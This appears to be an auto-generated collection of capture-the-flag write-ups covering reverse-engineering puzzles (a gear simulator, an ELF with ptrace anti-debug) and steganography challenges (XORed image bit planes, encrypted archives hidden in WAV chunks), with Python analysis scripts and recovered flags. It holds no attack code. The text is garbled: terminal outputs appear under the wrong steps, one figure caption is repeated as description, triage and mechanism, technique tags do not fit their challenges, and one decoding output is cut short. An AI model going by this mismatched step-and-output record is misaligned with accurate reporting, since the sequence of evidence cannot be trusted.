    return set()

rot = [row[:] for row in start_rot]

def step(r, c, d, fr, fc, has_from):
    if not (0 <= r < 5 and 0 <= c < 6):
        return
    ch = grid[r][c]
    if ch == '.':
        return
    p = ports(ch, rot[r][c])
    if d not in p:
        return
    h = hits[r][c]
    if h > 1:
        return
    has_adj = False
    for k in range(4):
        nr, nc = r + dr[k], c + dc[k]
        if 0 <= nr < 5 and 0 <= nc < 6:
            if hits[nr][nc] > 0 and (not has_from or nr != fr or nc != fc):
                has_adj = True
                break
    twist = 1 if (h == 1 or has_adj) else 0
    hits[r][c] = h + 1
    rot[r][c] = (rot[r][c] + 1 + 2 * twist) & 3
    for off in (1, 2, 3):
        nd = (d + off) & 3
        if nd in p:
            step(r + dr[nd], c + dc[nd], nd ^ 2, r, c, True)

for turn in range(7):
    hits = [[0]*6 for _ in range(5)]
    step(2, 0, 3, 0, 0, False)

ans = "\n".join(
    "".join("." if grid[r][c] == "." else str(rot[r][c]) for c in range(6))
    for r in range(5)
)
print("\nComputed resting tray:")
print(ans)

proc = subprocess.run(
    ["./the-machine"],
    input=(ans + "\n").encode(),
    capture_output=True,
)
print("\nBinary output:")
print(proc.stdout.decode())
```

- Screenshot: Binary And Starting Tray (`./evidence/the-machine-that-never-ran/01-binary-and-starting-tray.png`)

### Step 2: Challenge Overview
The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes cell `(2, 0)` on its left face (`d = 3`), propagating pulses through connected gear ports and rotating each...

*Output (Terminal Output 1):*
```text
THE MACHINE THAT NEVER RAN

The tray was set up and never wound. Starting positions:

000231
223222
12032.
223123
3033.0

The plunger strikes cell (2,0) on its marked face, once per turn.
Wind the spring 7 turns and let it run down.
Enter the resting tray: 5 lines of 6 characters (keep '.' for empty cells).

incorrect
```

- Screenshot: Embedded Gear Layout (`./evidence/the-machine-that-never-ran/02-embedded-gear-layout.png`)

### Step 3: Initial Observations
Running `file` on the attached binary identified it as a small, statically linked, stripped 64-bit x86-64 ELF executable (26,712 bytes).

*Output (Terminal Output 2):*
```text
100331
301132
22303.
222210
3010.0
```

- Screenshot: Simulation And Final Flag (`./evidence/the-machine-that-never-ran/03-simulation-and-final-flag.png`)

### Step 4: Technical Analysis
1. **Entry point and `main` (`0x1002d90` / `0x1002dd0`)**: - The starting orientations `rot[5][6]` are copied from `.rodata` (`0x1000330`–`0x100039f`) into `.bss` (`0x10085b0`–`0x100861f`), with `0x1008620` zeroed.

*Output (Terminal Output 3):*
```text
THE MACHINE THAT NEVER RAN

The tray was set up and never wound. Starting positions:

000231
223222
12032.
223123
3033.0

The plunger strikes cell (2,0) on its marked face, once per turn.
Wind the spring 7 turns and let it run down.
Enter the resting tray: 5 lines of 6 characters (keep '.' for empty cells).

BYPASS_CTF{the_machine_that_never_ran_remembers_who_moved_first}
```

### Step 5: Solution Walkthrough
1. **Inspect binary format and initial behavior**: Checked file metadata with `ls`/`file` and ran the binary to capture the starting orientation tray and task description.

### Step 6: Result
After 7 turns, the computed resting tray was: Passing this tray to `./the-machine` produced: **Flag:** `BYPASS_CTF{the_machine_that_never_ran_remembers_who_moved_first}`

## Verified Flag
```text
BYPASS_CTF{the_machine_that_never_ran_remembers_who_moved_first}
```

## Takeaway
Deterministic verification across all Reverse Engineering stages recovered The Machine That Never Ran.

---

### Tweaked

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** ELF / Binary RE

## Challenge Description
> Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

File: Artifact required

## Triage & Core Vulnerability Summary
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

**Core Mechanism:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Chronological Investigation & Execution
### Step 1: Tweaked
Approach-First ELF64 Reverse Engineering: .init_array ptrace Anti-Debug Unpacking, Opaque Predicate Decoy Elimination & Bijective S-Box Algebraic Inversion

### Step 2: Executive Summary
Tweaked is a 16,736-byte unstripped ELF64 x86-64 PIE binary (from challenge.c) that conceals its real flag validator behind three classic reverse-engineering layers: (1) an .init_array constructor (boot @ 0x1140) that uses ptrace(PTRACE_TRACEME) and a conditional move (cmove) to...

### Step 3: Binary & Section Map
An approach-first static triage of the unstripped ELF64 PIE image maps every constructor, validator, .rodata ciphertext table, and .bss runtime state variable before touching dynamic execution:

### Step 4: Step-by-Step Reversing & Algebraic Inversion
3.1 Anti-Debug & Constructor Unpacking (boot @ 0x1140) Registered in .init_array at 0x3d78, boot (0x1140) executes before main. It invokes ptrace(PTRACE_TRACEME, 0, 0, 0) and uses a branchless cmove instruction to select the unpacking key: 0x3c when untraced (ptrace returns 0),...

## Verified Flag
```text
BYPASS_CTF{tw34k3d_sb0x_n0t_4es_tr4c3_m3_1f_u_c4n}
```

## Takeaway
Pre-main Constructors & Silent Anti-Debug: Always inspect .init_array constructors before trusting runtime memory dumps; branchless anti-debug checks (ptrace + cmove) silently poison unpacked tables rather than aborting. Opaque Predicate Recognition: Check parity and algebraic identities on branch conditions—x*(x-1) & 1 is a classic always-even opaque predicate used to steer analysts toward decoy verifiers.

---

## Steganography

### Breath We Lost

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, LSB / Stego, Heap / ROP Pwn

## Challenge Description
> The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. The last researcher left behind a note: "The vocabulary is not on any single plate. Ignore what the eye can see.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Breath%20We%20Lost)

## Triage & Core Vulnerability Summary
This challenge combines multi-image LSB (least significant bit) steganography with a substitution cipher. Four seemingly ordinary radiograph PNG images hide a shared binary image across their combined LSB planes when combined via bitwise XOR. That hidden image provides a case-sensitive, 3-letter-token-to-character lexicon used to decode the given transmission into the flag.

- Extracting `The_Breath_We_Lost.zip` produced four PNG files (`Patient_01.png`–`Patient_04.png`) and `SHA256SUMS.txt`. - All four images share identical dimensions and format: `1024 × 1024`, `RGB`, `uint8`, with identical PNG metadata (`srgb: 0`, `gamma: 0.45455`, `dpi: (95.9866, 95.9866)`). - Pixel value ranges: - `Patient_01.png`: min `8`, max `189` - `Patient_02.png`: min `6`, max `193` - `Patient_03.png`: min `7`, max `191` - `Patient_04.png`: min `6`, max `195` - Checking channel differences confirmed every image is grayscale-encoded in RGB (`R == G == B` for all pixels across all four...

**Core Mechanism:** The challenge note directly points to the hiding mechanism: - *"The vocabulary is not on any single plate."* → The data is distributed across all four images. - *"Ignore what the eye can see. Even the smallest traces can cancel one another out."* → Bitwise XOR (`^`) on the least significant bit (bit 0) plane cancels out the random/masking LSB data, leaving the hidden binary image intact. When computing `arrs[0] ^ arrs[1] ^ arrs[2] ^ arrs[3]`: - Bit planes `1` through `4` show means close to `0.500` (statistically consistent with noise).

## Chronological Investigation & Execution
### Step 1: Inspect and extract the archive
The zip contents were listed and extracted into `extracted/` to examine the four radiograph files. Key output:

```bash
unzip -l media_1798307069380_6f485163.zip && mkdir -p extracted && unzip -o media_1798307069380_6f485163.zip -d extracted && ls -la extracted
```

*Output (Step Output):*
```text
Archive:  media_1798307069380_6f485163.zip
     Length      Date    Time    Name
   ---------  ---------- -----   ----
      800561  2026-12-24 19:13   Patient_01.png
      794010  2026-12-24 19:13   Patient_02.png
      802230  2026-12-24 19:13   Patient_03.png
      799505  2026-12-24 19:13   Patient_04.png
         405  2026-12-24 19:13   SHA256SUMS.txt
   ---------                     -------
     3196711                     5 files
```

- Screenshot: Archive And Integrity (`./evidence/breath-we-lost/01-archive-and-integrity.png`)

### Step 2: Inspect PNG metadata, dimensions, and value ranges
All four images were loaded with Pillow and converted to NumPy arrays to confirm identical resolution and alignment before pixel-wise operations. Output:

```bash
python3 -c "
   from PIL import Image
   import numpy as np

   imgs = [Image.open(f'extracted/Patient_0{i}.png') for i in range(1, 5)]
   for i, im in enumerate(imgs, 1):
       print(f'Patient_0{i}: mode={im.mode}, size={im.size}, info={im.info}')

   arrs = [np.array(im) for im in imgs]
   for i, a in enumerate(arrs, 1):
       print(f'Patient_0{i} shape={a.shape}, dtype={a.dtype}, min={a.min()}, max={a.max()}')
   "
```

*Output (Step Output):*
```text
Patient_01: mode=RGB, size=(1024, 1024), info={'srgb': 0, 'gamma': 0.45455, 'dpi': (95.9866, 95.9866)}
   Patient_02: mode=RGB, size=(1024, 1024), info={'srgb': 0, 'gamma': 0.45455, 'dpi': (95.9866, 95.9866)}
   Patient_03: mode=RGB, size=(1024, 1024), info={'srgb': 0, 'gamma': 0.45455, 'dpi': (95.9866, 95.9866)}
   Patient_04: mode=RGB, size=(1024, 1024), info={'srgb': 0, 'gamma': 0.45455, 'dpi': (95.9866, 95.9866)}
   Patient_01 shape=(1024, 1024, 3), dtype=uint8, min=8, max=189
   Patient_02 shape=(1024, 1024, 3), dtype=uint8, min=6, max=193
   Patient_03 shape=(1024, 1024, 3), dtype=uint8, min=7, max=191
   Patient_04 shape=(1024, 1024, 3), dtype=uint8, min=6, max=195
```

- Screenshot: Xor Bit Plane Analysis (`./evidence/breath-we-lost/02-xor-bit-plane-analysis.png`)

### Step 3: Check channel equality and XOR all four images across bit planes
To test whether data was hidden per channel or across bit planes, channel differences and the statistical distribution of each bit plane in the 4-way XOR were computed, and the bit-0 plane was exported as images. Output:

```bash
python3 -c "
   from PIL import Image
   import numpy as np

   arrs = [np.array(Image.open(f'extracted/Patient_0{i}.png')) for i in range(1, 5)]
   for i, a in enumerate(arrs, 1):
       rg = np.sum(a[:,:,0] != a[:,:,1])
       rb = np.sum(a[:,:,0] != a[:,:,2])
       gb = np.sum(a[:,:,1] != a[:,:,2])
       print(f'Patient_0{i}: R!=G: {rg}, R!=B: {rb}, G!=B: {gb}')

   xor_all = arrs[0] ^ arrs[1] ^ arrs[2] ^ arrs[3]
   for bit in range(8):
       plane = (xor_all >> bit) & 1
       print(f'XOR bit {bit}: mean={plane.mean():.6f}, unique_per_channel={[np.unique(plane[:,:,c], return_counts=True)[1].tolist() for c in range(3)]}')

   # Save XOR bit 0 image to view
   Image.fromarray(((xor_all & 1) * 255).astype(np.uint8)).save('xor_lsb.png')
   Image.fromarray((((xor_all[:,:,0] & 1) * 255)).astype(np.uint8)).save('xor_lsb_r.png')
   Image.fromarray((((xor_all[:,:,1] & 1) * 255)).astype(np.uint8)).save('xor_lsb_g.png')
   Image.fromarray((((xor_all[:,:,2] & 1) * 255)).astype(np.uint8)).save('xor_lsb_b.png')
   print('Saved xor_lsb images')
   "
```

*Output (Step Output):*
```text
Patient_01: R!=G: 0, R!=B: 0, G!=B: 0
   Patient_02: R!=G: 0, R!=B: 0, G!=B: 0
   Patient_03: R!=G: 0, R!=B: 0, G!=B: 0
   Patient_04: R!=G: 0, R!=B: 0, G!=B: 0
   XOR bit 0: mean=0.034822, unique_per_channel=[[1012063, 36513], [1012063, 36513], [1012063, 36513]]
   XOR bit 1: mean=0.500202, unique_per_channel=[[524076, 524500], [524076, 524500], [524076, 524500]]
   XOR bit 2: mean=0.500975, unique_per_channel=[[523266, 525310], [523266, 525310], [523266, 525310]]
   XOR bit 3: mean=0.498723, unique_per_channel=[[525627, 522949], [525627, 522949], [525627, 522949]]
   XOR bit 4: mean=0.501333, unique_per_channel=[[522890, 525686], [522890, 525686], [522890, 525686]]
   XOR bit 5: mean=0.480874, unique_per_channel=[[544343, 504233], [544343, 504233], [544343, 504233]]
   XOR bit 6: mean=0.371066, unique_per_channel=[[659485, 389091], [659485, 389091], [659485, 389091]]
   XOR bit 7: mean=0.194749, unique_per_channel=[[844367, 204209], [844367, 204209], [844367, 204209]]
   Saved xor_lsb images
```

- Screenshot: Recovered Quarantine Lexicon (`./evidence/breath-we-lost/03-recovered-quarantine-lexicon.png`)

### Step 4: Read the recovered lexicon image
Inspecting `xor_lsb_r.png` revealed the **Quarantine Field Lexicon** image (`CASE 04 | TOKEN = SYMBOL | CASE SENSITIVE`) containing the complete token-to-character mapping and the instruction: *"READ LEFT TO RIGHT. ONE TOKEN, ONE CHARACTER.

*Script (`decode.py`):*
```python
lexicon = {
    'ash':'a', 'bog':'b', 'cap':'c', 'dew':'d',
    'elm':'e', 'fog':'f', 'gap':'g', 'hex':'h',
    'ivy':'i', 'jar':'j', 'kit':'k', 'log':'l',
    'mud':'m', 'net':'n', 'oak':'o', 'pod':'p',
    'qat':'q', 'rag':'r', 'sap':'s', 'tar':'t',
    'urn':'u', 'vet':'v', 'web':'w', 'axe':'x',
    'yam':'y', 'zip':'z', 'ape':'A', 'bat':'B',
    'cup':'C', 'fin':'F', 'pin':'P', 'sun':'S',
    'tin':'T', 'yak':'Y', 'rut':'_', 'den':'{',
    'lid':'}'
}

msg = "bat yak pin ape sun sun rut cup tin fin den elm net dew urn rag elm rut ash net dew rut sap urn rag vet ivy vet elm lid"
tokens = msg.split()

print("=== QUARANTINE TRANSMISSION ===")
print("Lexicon entries:", len(lexicon))
print("Transmission tokens:", len(tokens))

print("\n=== TOKEN SUBSTITUTION ===")
for i in range(0, len(tokens), 5):
    print("  ".join(f"{t} -> {lexicon[t]}" for t in tokens[i:i+5]))

print("\n=== RECOVERED FLAG ===")
print("".join(lexicon[t] for t in tokens))
```

*Output (Terminal Output 1):*
```text
Archive:  media_1798307069380_6f485163.zip
     Length      Date    Time    Name
   ---------  ---------- -----   ----
      800561  2026-12-24 19:13   Patient_01.png
      794010  2026-12-24 19:13   Patient_02.png
      802230  2026-12-24 19:13   Patient_03.png
      799505  2026-12-24 19:13   Patient_04.png
         405  2026-12-24 19:13   SHA256SUMS.txt
   ---------                     -------
     3196711                     5 files
```

- Screenshot: Transmission Decoding And Flag (`./evidence/breath-we-lost/04-transmission-decoding-and-flag.png`)

### Step 5: Decode the transmission
Each of the 30 space-separated tokens from the prompt was mapped using the recovered lexicon via Python to avoid manual transcription errors. Output:

```bash
python3 -c "
   lexicon = {
       'ash': 'a', 'bog': 'b', 'cap': 'c', 'dew': 'd', 'elm': 'e',
       'fog': 'f', 'gap': 'g', 'hex': 'h', 'ivy': 'i', 'jar': 'j',
       'kit': 'k', 'log': 'l', 'mud': 'm',
       'net': 'n', 'oak': 'o', 'pod': 'p', 'qat': 'q', 'rag': 'r',
       'sap': 's', 'tar': 't', 'urn': 'u', 'vet': 'v', 'web': 'w',
       'axe': 'x', 'yam': 'y', 'zip': 'z',
       'ape': 'A', 'bat': 'B', 'cup': 'C', 'fin': 'F', 'pin': 'P',
       'sun': 'S', 'tin': 'T', 'yak': 'Y',
       'rut': '_', 'den': '{', 'lid': '}',
   }

   msg = 'bat yak pin ape sun sun rut cup tin fin den elm net dew urn rag elm rut ash net dew rut sap urn rag vet ivy vet elm lid'
   tokens = msg.split()
   decoded = ''.join(lexicon[t] for t in tokens)
   print(f'Token count: {len(tokens)}')
   for i, t in enumerate(tokens):
       print(f'{i+1:2d}: {t} -> {lexicon[t]}')
   print('\nFlag:', decoded)
   "
```

*Output (Step Output):*
```text
Token count: 30
    1: bat -> B
    2: yak -> Y
    3: pin -> P
    4: ape -> A
    5: sun -> S
    6: sun -> S
    7: rut -> _
    8: cup -> C
    9: tin -> T
   10: fin -> F
   11: den -> {
   12: elm -> e
   13: net -> n
   14: dew -> d
   15: urn -> u
   16: rag -> r
   17: elm -> e
   18: rut -> _
   19: ash -> a
   20: net -> n
   21: dew -> d
   22: rut -> _
   23: sap -> s
   24: urn -> u
   25: rag -> r
   26: vet -> v
   27: ivy -> i
```

## Verified Flag
```text
BYPASS_CTF{endure_and_survive}
```

## Takeaway
Deterministic verification across all Steganography stages recovered Breath We Lost.

---

### Dead Air Hymn

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> `Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential stereo DTMF packets protected by column-interleaved Hamming(7,4) FEC, framing sync markers...

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Dead%20Air%20Hymn)

## Triage & Core Vulnerability Summary
`Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential stereo DTMF packets protected by column-interleaved Hamming(7,4) FEC, framing sync markers (`DABCA1`), and CRC verification (documented via `nrly` chunk; recovered prior to this session as `DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762`). 2. A 55-record encrypted archive stored in the low nibbles of little-endian 16-bit samples inside a custom RIFF chunk (`nARC`), indexed by JSON metadata in the `nIDX` chunk.

Parsing the RIFF/WAVE header of `Dead_Air_Hymn.wav` revealed five chunks: **`nrly` chunk JSON:** **`nIDX` chunk JSON:**

**Core Mechanism:** 1. **`nARC` Extraction:** Reading the 4,704,852-byte `nARC` payload as little-endian unsigned 16-bit integers (`<u2`) and masking the low nibble (`& 0xF`) yields 2,352,426 nibbles. Packing consecutive nibble pairs (high nibble first) reconstructs a `1,176,213`-byte stream consisting of 55 length-prefixed (`u32le`) ciphertexts with **zero leftover bytes**. 2. **Chained Key Derivation:** For 1-based record number `seq`, the decryption keystream is: XORing `ciphertext` with `keystream` yields a `zlib` stream (header `78da` on all verified records).

## Chronological Investigation & Execution
### Step 1: Inspect RIFF chunks and verify environment
Parsed `fmt `, `nrly`, `data`, `nIDX`, and `nARC` chunks from `Dead_Air_Hymn.wav`. Verified `numpy`, `scipy`, and `sympy` availability.

```python
import struct, zlib, hashlib, json, os, numpy as np

WAV_PATH = "uploaded_media_1798289236337.wav"
DISPATCH = "DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762"

def extract_records():
    with open(WAV_PATH, "rb") as f:
        f.seek(1686218)
        raw = f.read(4704852)
    arr = np.frombuffer(raw, dtype="<u2")
    nibbles = (arr & 0xF).astype(np.uint8)
    data = ((nibbles[0::2] << 4) | nibbles[1::2]).tobytes()
    recs = []
    off = 0
    while off < len(data) and len(recs) < 55:
        (ln,) = struct.unpack_from("<I", data, off)
        off += 4
        recs.append(data[off:off+ln])
        off += ln
    assert len(recs) == 55
    return recs

def decrypt_record(recs, seq, prev_str):
    ct = recs[seq - 1]
    seed = b"DH" + struct.pack(">I", seq) + prev_str.encode("utf-8")
    ks = hashlib.shake_256(seed).digest(len(ct))
    pt_z = bytes(a ^ b for a, b in zip(ct, ks))
    pt = zlib.decompress(pt_z)
    if pt[:4] == b"NRC4":
        off = 4
        items = []
        while off < len(pt):
            (ln,) = struct.unpack_from("<I", pt, off)
            off += 4
            raw_item = pt[off:off+ln]
            off += ln
            try:
                items.append(json.loads(raw_item.decode("utf-8")))
            except Exception:
                items.append(raw_item)
        return items if len(items) > 1 else items[0]
    return pt.decode("utf-8")
```

### Step 2: Extract all 55 ciphertexts and confirm exact framing
Implemented `extract_records()` and `decrypt_record()` in `arc.py` and verified exact consumption of all `1,176,213` reconstructed bytes (`0` leftover bytes).

*Output (Terminal Output 1):*
```text
seed = b"DH" + struct.pack(">I", seq) + prev_str.encode("utf-8")
   keystream = SHAKE256(seed).digest(len(ciphertext))
```

### Step 3: Independently reproduce Records 1–18 from the dispatch seed
Using `DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762` (recovered in the prior session from the differential DTMF stream), solved Records 1–18 sequentially via `solve_01.py`–`solve_18.py`, confirming each matched handoff checkpoints (e.g., Record 3 initial cell `60789`, Record 6 prime `65543`, Record 7 QAP optimum `7272`,...

*Output (Terminal Output 2):*
```text
Item 0: 7,3
Item 1 cost: 165 ops len: 102

===========================================
FINAL FLAG (RECORD 55):
'BYPASS_CTF{dead_air_hymn_1d946854842a069aa56e4dec90da72fb}'
===========================================
```

### Step 4: Solve Record 19 and resolve the Record 20 decryption failure
- Instrumented Records 18, 19, and 20 key derivation to confirm `decrypt_record()` matched `nIDX` literally (`b"DH" || u32be(seq) || prev_utf8`). - Audited all 35 stations in `Relative Datum` against the recovered global frame transforms: - `true (17): S00,S05,S06,S07,S08,S13,S15,S20,S21,S22,S23,S24,S25,S28,S30,S33,S34` - `false (15):...

### Step 5: Solve Records 20–54 sequentially
Wrote dedicated solvers `solve_20.py` through `solve_54.py` reusing shared finite-field helpers in `gf.py` (Gaussian elimination, polynomial division, Berlekamp–Welch decoding, interpolation).

### Step 6: Decrypt Record 55 (Terminal Flag)
Solving Record 54 (`Perspective Survey`: `7,3`; `Sequence Alignment`: optimal cost `165`, 102 operations) produced the keystream for Record 55 (66 bytes), which decrypted and inflated directly to the UTF-8 flag.

## Verified Flag
```text
BYPASS_CTF{dead_air_hymn_1d946854842a069aa56e4dec90da72fb}
```

## Takeaway
Deterministic verification across all Steganography stages recovered Dead Air Hymn.

---

### Nocturne Relay

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Nocture%20Relay)

## Triage & Core Vulnerability Summary
`Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nARC`). Solving the challenge requires two stages: 1. **Stage 1 (`NR2` DTMF Relay):** Decode a clock-stretched, differential-stereo DTMF transmission inside the `data` chunk using a 16-tone pilot, alternating symbol durations, and column-major Hamming(7,4) FEC to recover a `DISPATCH-...` seed token. 2. **Stage 2 (`NRC4` Chained Archive):** Extract 61 encrypted records from the low nibbles of little-endian `u16` samples in the `nARC` chunk.

1. Audio format inspection via `file` and `wave`: 2. Channel comparison showed Left and Right are not identical (`L==R? False`, `max|L-R|: 9274`). 3. Parsing the RIFF container revealed three non-standard chunks alongside `fmt ` and `data`: 4. Dumping `nrly` and `nIDX` gave the exact specifications for both stages:

**Core Mechanism:** - **Differential Stereo & Clock Stretch (Stage 1):** Taking `S = (L - R) / 2` cancels common-mode decoy tones. FFT peak analysis across the file showed every DTMF frequency was scaled by approximately `0.97561` (`1 / 1.025`), indicating a `1.025×` sample-clock stretch. Multiplying the nominal durations `[480, 600]` by `1.025` gives exact integer symbol durations `[492, 615]`. - **DTMF Keymap & Packet Framing:** Segment 0 (`230..10082`, 16 symbols of length `615`) encodes the pilot `0123456789ABCDEF` on a permuted 4×4 DTMF grid.

## Chronological Investigation & Execution
### Step 1: 1. Nocturne Relay
**Points:** 250 **Solves:** 81 Solves **Author:** `jasuskixd`

*Script (`inspect_wav.py`):*
```python
import struct
import wave
import hashlib
from pathlib import Path

p = Path("Nocturne_Relay.wav")
b = p.read_bytes()

print("=== NOCTURNE RELAY ===")
print("File size:", len(b), "bytes")
print("SHA256:", hashlib.sha256(b).hexdigest())

with wave.open(str(p)) as w:
    print("Channels:", w.getnchannels())
    print("Sample rate:", w.getframerate(), "Hz")
    print("PCM resolution:", w.getsampwidth()*8, "bits")
    print("Frames:", w.getnframes())
    print("Duration:", w.getnframes()/w.getframerate(), "seconds")

print("\n=== RIFF CHUNK DIRECTORY ===")
print(f"{'Chunk':8} {'Offset':>10} {'Size':>10}")

pos = 12
while pos + 8 <= len(b):
    tag, n = struct.unpack_from("<4sI", b, pos)
    print(f"{tag.decode():8} {pos+8:10} {n:10}")
    pos += 8+n+(n%2)

print("\nTrailing bytes:", len(b)-pos)
```

- Screenshot: Wav Riff Inspection (`./evidence/nocturne-relay/01-wav-riff-inspection.png`)

### Step 2: Challenge Overview
`Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nARC`). Solving the challenge requires two stages: 1.

*Output (Terminal Output 1):*
```text
RIFF (little-endian) data, WAVE audio, Microsoft PCM, 16 bit, stereo 8000 Hz
channels: 2 sampwidth: 2 framerate: 8000 nframes: 421695 duration: 52.711875
min/max/mean/std: -13267 13173 20.383964713833457 4712.885645870452
```

- Screenshot: Dtmf Dispatch Recovery (`./evidence/nocturne-relay/02-dtmf-dispatch-recovery.png`)

### Step 3: Initial Observations
1. Audio format inspection via `file` and `wave`: 2. Channel comparison showed Left and Right are not identical (`L==R? False`, `max|L-R|: 9274`). 3. Parsing the RIFF container revealed three non-standard chunks alongside `fmt ` and `data`: 4.

*Output (Terminal Output 2):*
```text
File size: 8549346
Header: b'RIFF\xdas\x82\x00WAVE' RIFF size: 8549338
Chunk b'fmt ' at 12, size 16, next=36
Chunk b'nrly' at 36, size 256, next=300
Chunk b'data' at 300, size 1686780, next=1687088
Chunk b'nIDX' at 1687088, size 497
Chunk b'nARC' at 1687594, size 6861744
Total chunks: 5, end pos: 8549346, file size: 8549346
```

- Screenshot: Archive Payload Verification (`./evidence/nocturne-relay/03-archive-payload-verification.png`)

### Step 4: Technical Analysis
- **Differential Stereo & Clock Stretch (Stage 1):** Taking `S = (L - R) / 2` cancels common-mode decoy tones. FFT peak analysis across the file showed every DTMF frequency was scaled by approximately `0.97561` (`1 / 1.025`), indicating a `1.025×`...

*Output (Terminal Output 3):*
```text
Pilot unique keys: 16
Keymap grid (row x col):
  row 0 : ['0', '8', '7', '1']
  row 1 : ['A', '2', 'F', '4']
  row 2 : ['3', 'C', 'E', '5']
  row 3 : ['9', '6', 'B', 'D']
```

- Screenshot: Recovered Archive Checkpoints (`./evidence/nocturne-relay/04-recovered-archive-checkpoints.png`)

### Step 5: Solution Walkthrough
Step 1: Extract the RIFF Chunk Specifications Scanned the WAV header and dumped `nrly` and `nIDX` to discover the `NR2` DTMF protocol and the `nARC` (`NRC4`) 61-chunk archive format.

- Screenshot: Terminal Chunk61 Final Flag (`./evidence/nocturne-relay/05-terminal-chunk61-final-flag.png`)

### Step 6: Solution Script / Proof of Concept
Reusable `NRC4` decryption helper (`scratch/nrc4.py`):

## Verified Flag
```text
BYPASS_CTF{nocturne_relay_155faf4e66694bf62f8d6094d2c275e6}
```

## Takeaway
Deterministic verification across all Steganography stages recovered Nocturne Relay.

---

### The Brick Tax

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** Reed-Solomon / ECC, LSB / Stego, SAT / Z3 Solver

## Challenge Description
> Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/the-brick-tax)

## Triage & Core Vulnerability Summary
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

**Core Mechanism:** The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4-level grayscale palette, and bordered by Hamming(15,11) error-corrected edge dots. An approach-first strategy decomposes the solve into five clean stages: 1. Visual & Layer Triage: Isolate the XOR-recovered tile grid (SOLVED_xor.png) and 6× nearest-neighbor upscaled instruction band (top_text.png). 2.

## Chronological Investigation & Execution
### Step 1: The Brick Tax
Approach-First Steganography & Combinatorial Optimization: D4 Tile Normalization, Hamming(15,11) Edge Jigsaw, Broken-Profile Domino DP & 50-Bit Simulated Annealing

*Script (`inspect1.py`):*
```python
import struct, zlib, hashlib
from collections import Counter
from PIL import Image
import numpy as np

p = r"D:\CTF\BypassCTF\brick_tax\The_Brick_Tax (1).png"
data = open(p, "rb").read()
print("File size:", len(data))
print("SHA256:", hashlib.sha256(data).hexdigest())
print("Magic:", data[:8])

pos = 8
chunks = []
while pos < len(data):
    length = struct.unpack(">I", data[pos:pos+4])[0]
    ctype = data[pos+4:pos+8]
    cdata = data[pos+8:pos+8+length]
    crc = struct.unpack(">I", data[pos+8+length:pos+12+length])[0]
    calc_crc = zlib.crc32(ctype + cdata) & 0xFFFFFFFF
    ok = (crc == calc_crc)
    chunks.append((ctype, length, ok, pos))
    if ctype != b"IDAT":
        print(f"  [{pos}] {ctype!r} len={length} crc_ok={ok} data={cdata[:300]!r}")
    pos += 12 + length
    if ctype == b"IEND":
        break

print(f"Total chunks up to IEND: {len(chunks)}, IEND end pos: {pos}, trailing bytes: {len(data)-pos}")
if len(data) - pos > 0:
    tail = data[pos:]
    print("Trailing len:", len(tail))
    print("Trailing first 300:", tail[:300])
    print("Trailing last 200:", tail[-200:])

cc = Counter(c[0] for c in chunks)
print("Chunk counts:", dict(cc))
bad = [c for c in chunks if not c[2]]
print("Bad CRCs:", bad)

im = Image.open(p)
print("PIL:", im.format, im.mode, im.size)
print("info keys:", list(im.info.keys()))
for k, v in im.info.items():
    print(f"  {k}: {repr(v)[:300]}")

arr = np.array(im)
print("Array shape:", arr.shape, arr.dtype)
for i in range(arr.shape[2]):
    ch = arr[:, :, i]
